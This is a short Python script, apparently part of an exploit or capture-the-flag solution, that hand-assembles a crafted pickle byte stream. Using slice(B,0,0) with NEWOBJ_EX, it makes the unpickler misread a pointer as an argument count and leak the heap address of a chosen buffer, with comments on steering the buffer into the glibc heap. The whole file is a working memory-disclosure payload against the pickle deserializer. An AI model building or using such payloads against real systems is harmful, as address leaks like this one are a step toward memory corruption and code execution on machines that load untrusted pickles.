import struct, sys
from pk import *
# B = a ~1000-byte bytes (should go to glibc malloc / brk, not obmalloc, not mmap)
B = b'A'*1000
out  = PROTO + b'\x02'
out += gpu_global('builtins','range')          # cls
# S = slice(B, 0, 0) ; slice.start == B  => *(S+16) = address of B
out += gpu_global('builtins','slice')
out += binbytes(B)                              # push B
out += BININT1 + b'\x00'                         # 0
out += BININT1 + b'\x00'                         # 0
out += TUPLE3 + REDUCE                           # slice(B,0,0)
out += EMPTY_DICT
out += NEWOBJ_EX                                 # num_args = *(S+16) = &B  -> default case prints &B
out += STOP
sys.stdout.write(out.hex())
